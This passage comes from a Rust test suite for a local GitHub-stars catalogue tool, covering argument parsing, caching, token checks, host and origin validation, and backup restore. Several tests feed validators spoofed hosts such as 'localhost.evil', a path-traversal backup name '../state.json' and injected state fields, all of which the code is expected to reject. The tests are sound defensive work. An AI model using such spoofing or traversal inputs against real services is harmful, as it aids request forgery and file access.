        assert_eq!(parse_main_args(&args(&["--version"]), Some("0")).unwrap(), MainAction::Version);
        assert_eq!(parse_main_args(&args(&["--help"]), Some("0")).unwrap(), MainAction::Help);
        assert_eq!(parse_main_args(&args(&["search", "x"]), Some("notaport")).unwrap(),
                   MainAction::Run(Command::Search { query: "x".into() }));
        assert_eq!(parse_main_args(&args(&["--port", "9000"]), Some("notaport")).unwrap(),
                   MainAction::Serve { port: 9000 });
        assert!(parse_main_args(&[], Some("0")).is_err());
        for bad in [&["bogus"][..], &["--bogus"][..], &["--port"][..],
                    &["--port", "abc"][..], &["--port=0"][..], &["--port", "99999"][..],
                    &["list", "--bogus"][..], &["list", "--limit"][..],
                    &["list", "--limit", "abc"][..], &["list", "--limit=0"][..],
                    &["list", "extra"][..], &["show"][..], &["show", "a/b", "c/d"][..],
                    &["mcp", "extra"][..], &["search"][..], &["search", "--bogus"][..],
                    &["categories", "x"][..]] {
            assert!(parse_main_args(&args(bad), None).is_err(), "{bad:?}");
        }
        assert!(parse_main_args(&[], Some("notaport")).is_err());
        assert_eq!(
            parse_main_args(&args(&["list", "--category=AI", "--status", "want", "--limit=5"]), None).unwrap(),
            MainAction::Run(Command::List {
                category: Some("AI".into()), status: Some("want".into()), limit: 5 }));
        assert_eq!(
            parse_main_args(&args(&["search", "cat:ai", "-has:note"]), None).unwrap(),
            MainAction::Run(Command::Search { query: "cat:ai -has:note".into() }));
    }

    #[test]
    fn mcp_limit_validation() {
        assert_eq!(mcp_limit(&json!({})).unwrap(), 20);
        assert_eq!(mcp_limit(&json!({"limit": null})).unwrap(), 20);
        assert_eq!(mcp_limit(&json!({"limit": 5})).unwrap(), 5);
        assert_eq!(mcp_limit(&json!({"limit": 500})).unwrap(), 100);
        for bad in [json!({"limit": 0}), json!({"limit": -1}),
                    json!({"limit": 1.5}), json!({"limit": "5"})] {
            assert!(mcp_limit(&bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn query_tokenizer_and_dates() {
        assert_eq!(query_tokens("cat:ai \"self hosted\" -\"two words\" lang:rust"),
                   vec!["cat:ai", "\"self hosted\"", "-\"two words\"", "lang:rust"]);
        assert_eq!(query_tokens("  a   b "), vec!["a", "b"]);
        assert_eq!(query_tokens("\"unterminated phrase"), vec!["\"unterminated phrase"]);
        // Far-future date: age is negative, so within-N matches, older-than doesn't.
        assert!(date_op_matches("2999-01-01", "<90d"));
        assert!(!date_op_matches("2999-01-01", ">90d"));
        assert!(date_op_matches("2000-01-01", ">365d"));
        assert!(!date_op_matches("2000-01-01", "<365d"));
        assert!(!date_op_matches("", "<90d"));
        assert!(!date_op_matches("2999-01-01", "bogus"));
        assert!(!date_op_matches("2999-01-01", "<-5d"));
        let state = catalog_state();
        let repos = state_repos(&state);
        assert!(repo_matches(&state, &repos[0], "\"kernel\""));
        assert!(repo_matches(&state, &repos[0], "updated:<90d"));
        assert!(!repo_matches(&state, &repos[0], "updated:>90d"));
        assert!(!repo_matches(&state, &repos[0], "starred:<90d")); // no starred_at
    }

    #[test]
    fn categorize_confidence() {
        // Clear winner: no runner-up.
        let (cat, near) = categorize_scored(
            &repo("ollama", "Get up and running with large language models", &["llm", "ai"]));
        assert_eq!(cat, "AI & ML");
        assert_eq!(near, None);
        // No signal at all: Other, nothing near.
        assert_eq!(categorize_scored(&repo("mystery", "Does a thing", &[])),
                   ("Other", None));
        // is:uncertain matches only un-overridden close calls.
        let mut state = catalog_state();
        state["repos"][0]["near_category"] = json!("Games");
        let repos = state_repos(&state).to_vec();
        assert!(repo_matches(&state, &repos[0], "is:uncertain"));
        state["overrides"]["42"] = json!("Games");
        assert!(!repo_matches(&state, &repos[0], "is:uncertain"));
        // Any stored override confirms a close call, even the auto category.
        state["overrides"]["42"] = json!("Dev Tools");
        assert!(!repo_matches(&state, &repos[0], "is:uncertain"));
        // Empty overrides are ignored; an empty id value falls through to the
        // legacy full-name key instead of masking it.
        state["overrides"]["42"] = json!("");
        assert!(repo_matches(&state, &repos[0], "is:uncertain"));
        assert_eq!(category_for(&state, &repos[0]), "Dev Tools");
        state["overrides"]["Torvalds/Linux"] = json!("Games");
        assert!(!repo_matches(&state, &repos[0], "is:uncertain"));
        assert_eq!(category_for(&state, &repos[0]), "Games");
        // A near category equal to the auto category is not a close call.
        state["overrides"] = json!({});
        state["repos"][0]["near_category"] = json!("Dev Tools");
        let repos = state_repos(&state).to_vec();
        assert!(!repo_matches(&state, &repos[0], "is:uncertain"));
    }

    #[test]
    fn parses_link_last_page() {
        let header = "<https://api.github.com/user/starred?per_page=100&page=2>; rel=\"next\", \
                      <https://api.github.com/user/starred?per_page=100&page=14>; rel=\"last\"";
        assert_eq!(link_last_page(header), Some(14));
        // Single-page: only a next link, or no Link header at all.
        assert_eq!(link_last_page("<https://api.github.com/user/starred?page=2>; rel=\"next\""), None);
        assert_eq!(link_last_page(""), None);
        // `per_page=` must not be read as `page=`.
        assert_eq!(link_last_page("<https://api.github.com/x?per_page=100>; rel=\"last\""), None);
        assert_eq!(link_last_page("<https://api.github.com/x?page=7>; rel=\"last\""), Some(7));
        assert_eq!(link_last_page("<https://api.github.com/x?page=0>; rel=\"last\""), None);
    }

    #[test]
    fn star_writes_validate_and_need_token() {
        let body = r#"{"repos":["owner/a","not a repo","owner/b"]}"#;
        assert_eq!(star_write_names(body).unwrap(),
                   (vec!["owner/a".to_string(), "owner/b".to_string()], 0));
        assert_eq!(star_write_names("not json").unwrap_err().0, 400);
        assert_eq!(star_write_names("{}").unwrap_err().0, 400);
        let many: Vec<String> = (0..205).map(|i| format!("\"owner/r{i}\"")).collect();
        let capped = format!("{{\"repos\":[{}]}}", many.join(","));
        let (names, truncated) = star_write_names(&capped).unwrap();
        assert_eq!((names.len(), truncated), (200, 5));
        // Unstar and its Undo both refuse to run without a UI token.
        let deadline = Instant::now() + Duration::from_secs(60);
        assert!(unstar(body, None, deadline).unwrap_err().1.contains("Unstarring needs"));
        let (code, msg) = restar(body, None, deadline).unwrap_err();
        assert_eq!(code, 401);
        assert!(msg.contains("Undoing an Unstar needs"));
        assert_eq!(restar("not json", Some("token"), deadline).unwrap_err().0, 400);
    }

    #[test]
    fn etag_cache_budget_and_file_cap() {
        let mut map = HashMap::new();
        etag_put_limited(&mut map, "a".into(), "e1".into(), json!({"x": 1}), None, 2, 1000);
        map.get_mut("a").unwrap().used = Instant::now() - Duration::from_secs(3);
        etag_put_limited(&mut map, "b".into(), "e2".into(), json!({"x": 2}), Some(7), 2, 1000);
        map.get_mut("b").unwrap().used = Instant::now() - Duration::from_secs(2);
        etag_put_limited(&mut map, "c".into(), "e3".into(), json!({"x": 3}), None, 2, 1000);
        assert!(!map.contains_key("a"));
        assert_eq!(map.len(), 2);
        assert_eq!(map["b"].last_page, Some(7));
        // Byte budget evicts expired/oldest entries instead of clearing all.
        let mut bytes_map = HashMap::new();
        let one = json!({"x": 1});
        let unit = json_size(&one);
        etag_put_limited(&mut bytes_map, "a".into(), "e1".into(), one.clone(), None, 10, unit * 2);
        bytes_map.get_mut("a").unwrap().used = Instant::now() - Duration::from_secs(5);
        etag_put_limited(&mut bytes_map, "b".into(), "e2".into(), one.clone(), None, 10, unit * 2);
        bytes_map.get_mut("b").unwrap().used = Instant::now() - Duration::from_secs(4);
        etag_put_limited(&mut bytes_map, "c".into(), "e3".into(), one.clone(), None, 10, unit * 2);
        assert!(!bytes_map.contains_key("a"));
        assert!(bytes_map.contains_key("b") && bytes_map.contains_key("c"));
        // Oversized entries are rejected without evicting existing entries.
        etag_put_limited(&mut bytes_map, "big".into(), "e4".into(),
            json!({"x": "long".repeat(50)}), None, 10, unit * 2);
        assert!(!bytes_map.contains_key("big"));
        assert_eq!(bytes_map.len(), 2);
        // Loading parses bounded files and skips entries beyond the budget.
        let loaded = load_etag_cache_from(
            r#"{"k":{"etag":"e","body":{"a":1},"last":2}}"#);
        assert_eq!(loaded["k"].last_page, Some(2));
        assert_eq!(loaded["k"].etag, "e");
        let dir = temp_dir("cachecap");
        let path = dir.join("cache.json");
        std::fs::write(&path, "0123456789").unwrap();
        assert_eq!(read_limited_text(&path, 10).as_deref(), Some("0123456789"));
        assert!(read_limited_text(&path, 9).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn fatal_status_and_deadline_helpers() {
        assert!(fatal_github_status(401, ""));
        assert!(fatal_github_status(429, "slow down"));
        assert!(fatal_github_status(403, "GitHub API rate limit hit"));
        assert!(fatal_github_status(403, "GitHub: Resource not accessible"));
        assert!(!fatal_github_status(404, ""));
        assert!(!fatal_github_status(500, ""));
        assert!(fatal_github_message("Bad credentials"));
        assert!(fatal_github_message("API rate limit exceeded"));
        assert!(!fatal_github_message("Could not resolve to a Repository"));
        let timeout = remaining_timeout(Instant::now() + Duration::from_secs(120)).unwrap();
        assert!(timeout <= CALL_TIMEOUT);
        let past = Instant::now() - Duration::from_millis(1);
        assert_eq!(remaining_timeout(past).unwrap_err().0, 504);
    }

    #[test]
    fn single_flight_wakes_waiters_and_cleans_up() {
        let key = format!("flight-{}-{}", std::process::id(),
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)
                .unwrap().as_nanos());
        let flight = Arc::new(Flight { result: Mutex::new(None), ready: Condvar::new() });
        flights().lock().unwrap().insert(key.clone(), Arc::clone(&flight));
        let waiting_on = Arc::clone(&flight);
        let waiter = std::thread::spawn(move || {
            let mut guard = waiting_on.result.lock().unwrap();
            loop {
                if let Some(result) = guard.clone() { return result; }
                guard = waiting_on.ready.wait(guard).unwrap();
            }
        });
        let leader = FlightLeader { key: key.clone(), flight, finished: false };
        leader.complete(Ok((json!({"ok": true}), Some(3)))).unwrap();
        let got = waiter.join().unwrap().unwrap();
        assert_eq!(got.0["ok"], true);
        assert_eq!(got.1, Some(3));
        assert!(!flights().lock().unwrap().contains_key(&key));
    }

    #[test]
    fn single_flight_drop_wakes_waiters_with_error() {
        let key = format!("flight-drop-{}-{}", std::process::id(),
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)
                .unwrap().as_nanos());
        let flight = Arc::new(Flight { result: Mutex::new(None), ready: Condvar::new() });
        flights().lock().unwrap().insert(key.clone(), Arc::clone(&flight));
        let waiting_on = Arc::clone(&flight);
        let waiter = std::thread::spawn(move || {
            let mut guard = waiting_on.result.lock().unwrap();
            loop {
                if let Some(result) = guard.clone() { return result; }
                guard = waiting_on.ready.wait(guard).unwrap();
            }
        });
        {
            // Dropped without complete(), as when the leader unwinds.
            let _leader = FlightLeader { key: key.clone(), flight, finished: false };
        }
        let err = waiter.join().unwrap().unwrap_err();
        assert_eq!(err.0, 500);
        assert!(!flights().lock().unwrap().contains_key(&key));
    }

    #[test]
    fn builds_vscodethemes_theme_url() {
        let want = "https://vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark?_data=routes%2Fe.%24slug.%24theme";
        assert_eq!(vscodethemes_link("https://vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark").unwrap(), want);
        assert_eq!(vscodethemes_link("  https://www.vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark/?language=js#top  ").unwrap(), want);
        assert_eq!(vscodethemes_link("http://vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark").unwrap(), want);
        assert_eq!(vscodethemes_link("HTTPS://VSCODETHEMES.COM/e/sainnhe.gruvbox-material/gruvbox-material-dark").unwrap(), want);
        // Only vscodethemes.com theme page links are fetched; anything else is refused.
        for bad in [
            "", "vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "https://example.com/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "https://vscodethemes.com.evil.example/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "https://user@vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "https://vscodethemes.com:8443/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "ftp://vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark",
            "https://vscodethemes.com/", "https://vscodethemes.com/e/a.b", "https://vscodethemes.com/e/a.b/c/d",
            "https://vscodethemes.com/e/nodot/theme", "https://vscodethemes.com/e/a.b/..", "https://vscodethemes.com/e/a.b/.hidden",
            "https://vscodethemes.com/e/a.b/th eme", "https://vscodethemes.com/e//theme",
        ] {
            assert_eq!(vscodethemes_link(bad).unwrap_err().0, 400, "{bad}");
        }
    }

    #[test]
    fn extracts_vscodethemes_theme() {
        let body = json!({"results":{"extensions":[{"name":"gruvbox-material",
            "theme":{"displayName":"Gruvbox Material Dark","editorBackground":"#282827"}}]}});
        let out = theme_link_from_body(&body).unwrap();
        assert_eq!(out["theme"]["displayName"], "Gruvbox Material Dark");
        assert_eq!(out["theme"]["editorBackground"], "#282827");
        for bad in [json!({"results":{"extensions":[]}}), json!({"results":{"extensions":[{"theme":null}]}}),
                    json!({"results":{"extensions":[{"theme":{}}]}}), json!({})] {
            assert_eq!(theme_link_from_body(&bad).unwrap_err().0, 404, "{bad}");
        }
    }

    #[test]
    fn api_token_shape_and_compare() {
        let token = new_api_token().unwrap();
        assert_eq!(token.len(), 64);
        assert!(token.bytes().all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase()));
        assert_ne!(token, new_api_token().unwrap());
        assert!(api_token_matches(Some(&token), &token));
        assert!(!api_token_matches(None, &token));
        assert!(!api_token_matches(Some(""), &token));
        assert!(!api_token_matches(Some(&token[..63]), &token));
        let mut wrong = token.clone().into_bytes();
        wrong[0] = if wrong[0] == b'0' { b'1' } else { b'0' };
        assert!(!api_token_matches(Some(std::str::from_utf8(&wrong).unwrap()), &token));
    }

    #[test]
    fn host_and_origin_match_bound_port() {
        assert!(host_allowed("127.0.0.1:7878", 7878));
        assert!(host_allowed("LOCALHOST:7878", 7878));
        assert!(host_allowed("[::1]:7878", 7878));
        assert!(host_allowed(" localhost:7878 ", 7878));
        assert!(!host_allowed("127.0.0.1:7879", 7878));
        assert!(!host_allowed("127.0.0.1", 7878));
        assert!(!host_allowed("localhost.evil:7878", 7878));
        assert!(!host_allowed("localhost:7878.evil", 7878));
        assert!(!host_allowed("127.0.0.1:7878/path", 7878));
        assert!(!host_allowed("localhost:+7878", 7878));
        assert!(!host_allowed("localhost:07878", 7878));
        assert!(!host_allowed("", 7878));
        assert!(host_allowed("127.0.0.1", 80));
        assert!(host_allowed("localhost:80", 80));
        assert!(host_allowed("[::1]:80", 80));
        assert!(!host_allowed("localhost:81", 80));

        assert!(origin_allowed(None, 7878));
        assert!(origin_allowed(Some("http://127.0.0.1:7878"), 7878));
        assert!(origin_allowed(Some("http://localhost:7878"), 7878));
        assert!(origin_allowed(Some("HTTP://[::1]:7878"), 7878));
        assert!(origin_allowed(Some("http://localhost"), 80));
        for bad in [
            "https://127.0.0.1:7878", "http://localhost:7879", "http://127.0.0.1:7878/path",
            "http://localhost.evil:7878", "null", "", "http://localhost:7878.evil",
            "http://localhost:7878 http://localhost:7878", "http://user@127.0.0.1:7878",
        ] {
            assert!(!origin_allowed(Some(bad), 7878), "{bad}");
        }
    }

    #[test]
    fn html_response_sets_framing_headers() {
        let resp = html_response("<p>x</p>");
        let header = |name: &str| resp.headers().iter()
            .find(|h| h.field.as_str().as_str().eq_ignore_ascii_case(name))
            .map(|h| h.value.as_str().to_string());
        assert_eq!(header("x-frame-options").as_deref(), Some("DENY"));
        let csp = header("content-security-policy").unwrap_or_default();
        assert!(csp.contains("frame-ancestors 'none'"));
        assert!(csp.contains("base-uri 'none'"));
        assert!(csp.contains("form-action 'none'"));
        assert!(csp.contains("script-src 'self' 'unsafe-inline'"));
    }

    #[test]
    fn releases_reply_reports_auth_and_stopped() {
        let ok = releases_reply(vec![json!({"repo": "a/b", "tag": "v1"})], 1, 2, false, None);
        assert_eq!(ok["auth"], false);
        assert!(ok["stopped"].is_null());
        assert_eq!(ok["releases"][0]["repo"], "a/b");
        assert_eq!(ok["invalid"], 1);
        assert_eq!(ok["truncated"], 2);
        let stopped = releases_reply(vec![], 0, 0, true, Some((403, "rate limit".into())));
        assert_eq!(stopped["auth"], true);
        assert_eq!(stopped["stopped"]["code"], 403);
        assert_eq!(stopped["stopped"]["message"], "rate limit");
        assert_eq!(stopped["stopped"]["fatal"], true);
        assert!(stopped["releases"].as_array().unwrap().is_empty());
        let timed_out = releases_reply(vec![], 0, 0, false, Some((504, "deadline".into())));
        assert_eq!(timed_out["stopped"]["fatal"], false);
    }

    #[test]
    fn restore_point_names_and_utc_clock() {
        assert_eq!(utc_parts(0), (1970, 1, 1, 0, 0, 0, 0));
        assert_eq!(utc_parts(1709210096789), (2024, 2, 29, 12, 34, 56, 789));
        assert_eq!(daily_backup_name(1709210096789), "state-2024-02-29.json");
        assert_eq!(pre_restore_backup_name(1709210096789), "state-2024-02-29T12-34-56-789Z.json");
        assert_eq!(backup_label("state-2024-02-29.json"), "2024-02-29");
        assert_eq!(backup_label("state-2024-02-29T12-34-56-789Z.json"), "2024-02-29 12:34 UTC");
        for good in ["state-2024-02-29.json", "state-2024-02-29T12-34-56-789Z.json"] {
            assert!(valid_backup_name(good), "{good}");
        }
        for bad in ["state.json", "state.json.bak", "../state.json", "state-2024-02-30.json",
            "state-2023-02-29.json", "state-2024-13-01.json", "state-2024-2-9.json",
            "state-2024-02-29T24-00-00-000Z.json", "state-2024-02-29T12-60-00-000Z.json",
            "state-2024-02-29T12-00-00-000.json", "state-2024-02-29.json.tmp", "notes.txt"] {
            assert!(!valid_backup_name(bad), "{bad}");
        }
    }

    #[test]
    fn restore_point_daily_snapshot_uses_previous_good_state_once_per_day() {
        let dir = temp_dir("restore-daily");
        let prev = json!({
            "repos": [{"id": 1, "full_name": "old/repo"}],
            "source": "old", "personal": {"old/repo": {"note": "keep"}},
            "token": "ghp_secret", "unknown_field": true, "updated_at": 5000
        });
        std::fs::write(dir.join("state.json"), prev.to_string()).unwrap();
        let before = epoch_ms();
        write_state_in(r#"{"repos":[],"base_updated_at":5000,"source":"new"}"#, &dir).unwrap();
        let after = epoch_ms();
        let bdir = dir.join("backups");
        let snap_path = [daily_backup_name(before), daily_backup_name(after)].into_iter()
            .map(|n| bdir.join(n)).find(|p| p.is_file())
            .expect("daily snapshot missing");
        let snap: Value = serde_json::from_str(&std::fs::read_to_string(&snap_path).unwrap()).unwrap();
        assert_eq!(snap["source"], "old");
        assert_eq!(snap["repos"][0]["full_name"], "old/repo");
        assert_eq!(snap["personal"]["old/repo"]["note"], "keep");
        assert!(snap.get("token").is_none());
        assert!(snap.get("unknown_field").is_none());
        assert!(snap.get("base_updated_at").is_none());
        assert!(snap.get("updated_at").is_none());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(std::fs::metadata(&snap_path).unwrap().permissions().mode() & 0o777, 0o600);
            assert_eq!(std::fs::metadata(&bdir).unwrap().permissions().mode() & 0o777, 0o700);
        }
        // A second write on the same UTC day leaves the daily snapshot alone.
        let v2 = read_state_version_in(&dir);
        write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v2},"source":"third"}}"#), &dir).unwrap();
        let again: Value = serde_json::from_str(&std::fs::read_to_string(&snap_path).unwrap()).unwrap();
        assert_eq!(again["source"], "old");
        let day_ms = (after / 86_400_000) * 86_400_000;
        assert_ne!(daily_backup_name(day_ms.saturating_sub(1)), daily_backup_name(day_ms));
        // A new UTC day takes a fresh snapshot; the same day does not.
        let dir2 = temp_dir("restore-days");
        let prev2 = json!({"repos": [], "source": "daycheck"});
        let day1 = 1_700_000_000_000u64;
        let d1 = snapshot_daily_if_needed(&dir2, &prev2, day1).unwrap().unwrap();
        assert_eq!(d1, daily_backup_name(day1));
        assert!(snapshot_daily_if_needed(&dir2, &prev2, day1 + 3_600_000).unwrap().is_none());
        let d2 = snapshot_daily_if_needed(&dir2, &prev2, day1 + 86_400_000).unwrap().unwrap();
        assert_ne!(d1, d2);
        assert!(dir2.join("backups").join(&d1).is_file());
        assert!(dir2.join("backups").join(&d2).is_file());
        // If pruning evicts today's daily file after a pre-restore copy from
        // today was taken, the same UTC day must not get a second daily copy.
        let pre_same_day = pre_restore_backup_name(day1 + 7_200_000);
        std::fs::write(dir2.join("backups").join(&pre_same_day),
            r#"{"repos":[],"source":"pre"}"#).unwrap();
        std::fs::remove_file(dir2.join("backups").join(&d1)).unwrap();
        assert!(snapshot_daily_if_needed(&dir2, &prev2, day1 + 7_200_000).unwrap().is_none());
        assert!(!dir2.join("backups").join(&d1).exists());
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&dir2);
    }

    #[test]
    fn restore_rejects_changes_since_the_last_browser_save() {
        let dir = temp_dir("restore-conflict");
        let name = "state-2020-01-02.json";
        let backups = ensure_backups_dir(&dir).unwrap();
        std::fs::write(backups.join(name), r#"{"repos":[],"source":"old"}"#).unwrap();
        let current = write_state_in(r#"{"repos":[],"source":"new"}"#, &dir).unwrap();
        let version = state_version(&current).unwrap();
        assert_eq!(restore_backup_in(&dir, name, Some(version - 1)).unwrap_err().0, 409);
        assert_eq!(read_state_in(&dir)["source"], "new");
        assert_eq!(backup_files(&backups).len(), 1);
        restore_backup_in(&dir, name, Some(version)).unwrap();
        assert_eq!(read_state_in(&dir)["source"], "old");
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn restore_point_restore_bumps_version_keeps_bak_and_saves_pre_restore() {
        let dir = temp_dir("restore-normal");
        let bdir = dir.join("backups");
        std::fs::create_dir_all(&bdir).unwrap();
        let snap_name = "state-2020-01-02.json";
        std::fs::write(bdir.join(snap_name), json!({
            "repos": [{"id": 1, "full_name": "old/repo"}],
            "source": "snapshot", "token": "ghp_leak", "junk": 1
        }).to_string()).unwrap();
        let current = json!({"repos": [{"id": 2, "full_name": "new/repo"}],
            "source": "current", "updated_at": 9000});
        std::fs::write(dir.join("state.json"), current.to_string()).unwrap();
        std::fs::write(dir.join("state.json.bak"), json!({"repos": [],
            "source": "older", "updated_at": 8000}).to_string()).unwrap();
        let out = restore_backup_in(&dir, snap_name, None).unwrap();
        assert_eq!(out["ok"], true);
        assert_eq!(out["restored"], snap_name);
        assert_eq!(out["projects"], 1);
        let pre = out["pre_restore"].as_str().unwrap().to_string();
        assert!(valid_backup_name(&pre), "{pre}");
        assert!(bdir.join(&pre).is_file());
        let back = read_state_in(&dir);
        assert_eq!(back["source"], "snapshot");
        assert_eq!(back["repos"][0]["full_name"], "old/repo");
        let restored_ver = back["updated_at"].as_u64().unwrap();
        assert!(restored_ver > 9000);
        assert_eq!(read_state_version_in(&dir), restored_ver);
        assert!(back.get("token").is_none());
        assert!(back.get("junk").is_none());
        assert!(back.get("base_updated_at").is_none());
        let bak = std::fs::read_to_string(dir.join("state.json.bak")).unwrap();
        assert!(bak.contains("\"current\""));
        let pre_val: Value = serde_json::from_str(&std::fs::read_to_string(bdir.join(&pre)).unwrap()).unwrap();
        assert_eq!(pre_val["source"], "current");
        assert_eq!(pre_val["repos"][0]["full_name"], "new/repo");
        // The first write that day was this restore, so a daily copy of the
        // same previous good state exists in addition to the pre-restore copy.
        let daily: Vec<String> = backup_files(&bdir).into_iter().map(|f| f.name)
            .filter(|n| !n.contains('T') && n != snap_name).collect();
        assert_eq!(daily.len(), 1, "{daily:?}");
        let daily_val: Value = serde_json::from_str(
            &std::fs::read_to_string(bdir.join(&daily[0])).unwrap()).unwrap();
        assert_eq!(daily_val["source"], "current");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(std::fs::metadata(dir.join("state.json")).unwrap().permissions().mode() & 0o777, 0o600);
            assert_eq!(std::fs::metadata(bdir.join(&pre)).unwrap().permissions().mode() & 0o777, 0o600);
        }
        // A stored version far in the future still moves forward, and every
        // restore saves its own pre-restore copy (even within the same ms).
        std::fs::write(dir.join("state.json"), json!({
            "repos": [], "source": "future", "updated_at": 4102444800000u64
        }).to_string()).unwrap();
        let out2 = restore_backup_in(&dir, snap_name, None).unwrap();
        assert_eq!(out2["updated_at"], 4102444800001u64);
        let pre2 = out2["pre_restore"].as_str().unwrap().to_string();
        assert_ne!(pre, pre2);
        assert!(bdir.join(&pre2).is_file());
        let pre2_val: Value = serde_json::from_str(&std::fs::read_to_string(bdir.join(&pre2)).unwrap()).unwrap();
        assert_eq!(pre2_val["source"], "future");
        let listing = list_backups_in(&dir);
        let items = listing["backups"].as_array().unwrap();
        assert_eq!(items.len(), 4);
        assert_eq!(items[0]["name"].as_str(), Some(pre2.as_str()));
        assert_eq!(items[0]["projects"], 0);
        assert!(items.iter().all(|i| i["created_at"].as_u64().unwrap() > 0));
        assert!(items.iter().all(|i| i["size"].as_u64().unwrap() > 0));
        assert!(items.iter().any(|i| i["name"] == snap_name && i["projects"] == 1));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_point_works_with_corrupt_or_missing_primary() {
        let dir = temp_dir("restore-corrupt");
        let bdir = dir.join("backups");
        std::fs::create_dir_all(&bdir).unwrap();
        let snap_name = "state-2020-02-03.json";
        std::fs::write(bdir.join(snap_name), json!({
            "repos": [{"id": 1, "full_name": "snap/repo"}], "source": "snap"
        }).to_string()).unwrap();
        std::fs::write(dir.join("state.json"), "{broken json").unwrap();
        let bak_text = json!({
            "repos": [{"id": 2, "full_name": "bak/repo"}], "source": "bak",
            "updated_at": 7000, "token": "ghp_bak"
        }).to_string();
        std::fs::write(dir.join("state.json.bak"), &bak_text).unwrap();
        let out = restore_backup_in(&dir, snap_name, None).unwrap();
        assert_eq!(out["ok"], true);
        let pre = out["pre_restore"].as_str().unwrap().to_string();
        assert!(bdir.join(&pre).is_file());
        let pre_val: Value = serde_json::from_str(&std::fs::read_to_string(bdir.join(&pre)).unwrap()).unwrap();
        assert_eq!(pre_val["source"], "bak");
        assert!(pre_val.get("token").is_none());
        let back = read_state_in(&dir);
        assert_eq!(back["source"], "snap");
        assert!(back["updated_at"].as_u64().unwrap() > 7000);
        // The corrupt primary never overwrote the last good .bak.
        assert_eq!(std::fs::read_to_string(dir.join("state.json.bak")).unwrap(), bak_text);
        let _ = std::fs::remove_dir_all(&dir);

        // Missing primary and no backup: restore still works, with no pre-restore copy.
        let dir2 = temp_dir("restore-missing");
        let bdir2 = dir2.join("backups");
        std::fs::create_dir_all(&bdir2).unwrap();
        std::fs::write(bdir2.join("state-2021-04-05.json"), json!({
            "repos": [{"id": 3, "full_name": "fresh/repo"}], "source": "fresh"
        }).to_string()).unwrap();
        let out2 = restore_backup_in(&dir2, "state-2021-04-05.json", None).unwrap();
        assert_eq!(out2["projects"], 1);
        assert!(out2["pre_restore"].is_null());
        let back2 = read_state_in(&dir2);
        assert_eq!(back2["source"], "fresh");
        assert!(back2["updated_at"].as_u64().unwrap() > 0);
        // Invalid UTF-8 primary is also replaced, keeping a valid .bak.
        std::fs::write(dir2.join("state.json"), [0xff, 0xfe, 0x00]).unwrap();
        let good_bak = json!({"repos": [], "source": "binary-bak", "updated_at": 1234}).to_string();
        std::fs::write(dir2.join("state.json.bak"), &good_bak).unwrap();
        let out3 = restore_backup_in(&dir2, "state-2021-04-05.json", None).unwrap();
        assert!(out3["pre_restore"].is_string());
        assert_eq!(std::fs::read_to_string(dir2.join("state.json.bak")).unwrap(), good_bak);
        assert_eq!(read_state_in(&dir2)["source"], "fresh");
        let _ = std::fs::remove_dir_all(&dir2);

        // A JSON primary with invalid field types is not a good state: fall
        // back to .bak, bump past its version, and never overwrite .bak.
        let dir3 = temp_dir("restore-shape");
        let bdir3 = dir3.join("backups");
        std::fs::create_dir_all(&bdir3).unwrap();
        let snap3 = "state-2022-05-06.json";
        std::fs::write(bdir3.join(snap3), json!({
            "repos": [{"id": 5, "full_name": "shape/snap"}], "source": "snap3"
        }).to_string()).unwrap();
        std::fs::write(dir3.join("state.json"), json!({
            "repos": "bad", "source": "garbage", "updated_at": 4102444800000u64,
            "token": "leak"
        }).to_string()).unwrap();
        let good_bak3 = json!({
            "repos": [{"id": 6, "full_name": "shape/bak-one"},
                {"id": 7, "full_name": "shape/bak-two"}],
            "source": "good-bak", "updated_at": 8000, "token": "ghp_bak"
        }).to_string();
        std::fs::write(dir3.join("state.json.bak"), &good_bak3).unwrap();
        let out4 = restore_backup_in(&dir3, snap3, None).unwrap();
        assert_eq!(out4["updated_at"], 4102444800001u64);
        let pre4 = out4["pre_restore"].as_str().unwrap().to_string();
        let pre4_val: Value = serde_json::from_str(
            &std::fs::read_to_string(bdir3.join(&pre4)).unwrap()).unwrap();
        assert_eq!(pre4_val["source"], "good-bak");
        assert_eq!(pre4_val["repos"].as_array().unwrap().len(), 2);
        assert!(pre4_val.get("token").is_none());
        assert_eq!(std::fs::read_to_string(dir3.join("state.json.bak")).unwrap(), good_bak3);
        let back4 = read_state_in(&dir3);
        assert_eq!(back4["source"], "snap3");
        assert_eq!(back4["updated_at"], 4102444800001u64);
        // Every listed snapshot is valid; the malformed primary never became one.
        let listing4 = list_backups_in(&dir3);
        let items4 = listing4["backups"].as_array().unwrap();
        assert_eq!(items4.len(), 3, "{items4:?}");
        assert!(items4.iter().any(|i|
            i["name"].as_str() == Some(pre4.as_str()) && i["projects"] == 2));
        assert!(items4.iter().any(|i| i["projects"] == 1));
        let _ = std::fs::remove_dir_all(&dir3);
    }

    #[test]
    fn restore_point_rejects_bad_names_and_files() {
        let dir = temp_dir("restore-bad");
        let bdir = dir.join("backups");
        std::fs::create_dir_all(&bdir).unwrap();
        for (name, text) in [
            ("state-2024-01-02.json", "not json"),
            ("state-2024-01-03.json", r#"{"repos":"nope"}"#),
            ("state-2024-01-04.json", r#"{"personal":[]}"#),
            ("state-2024-01-05.json", r#"{"token":"x","evil":1}"#),
            ("state-2024-01-06.json", "[1,2,3]"),
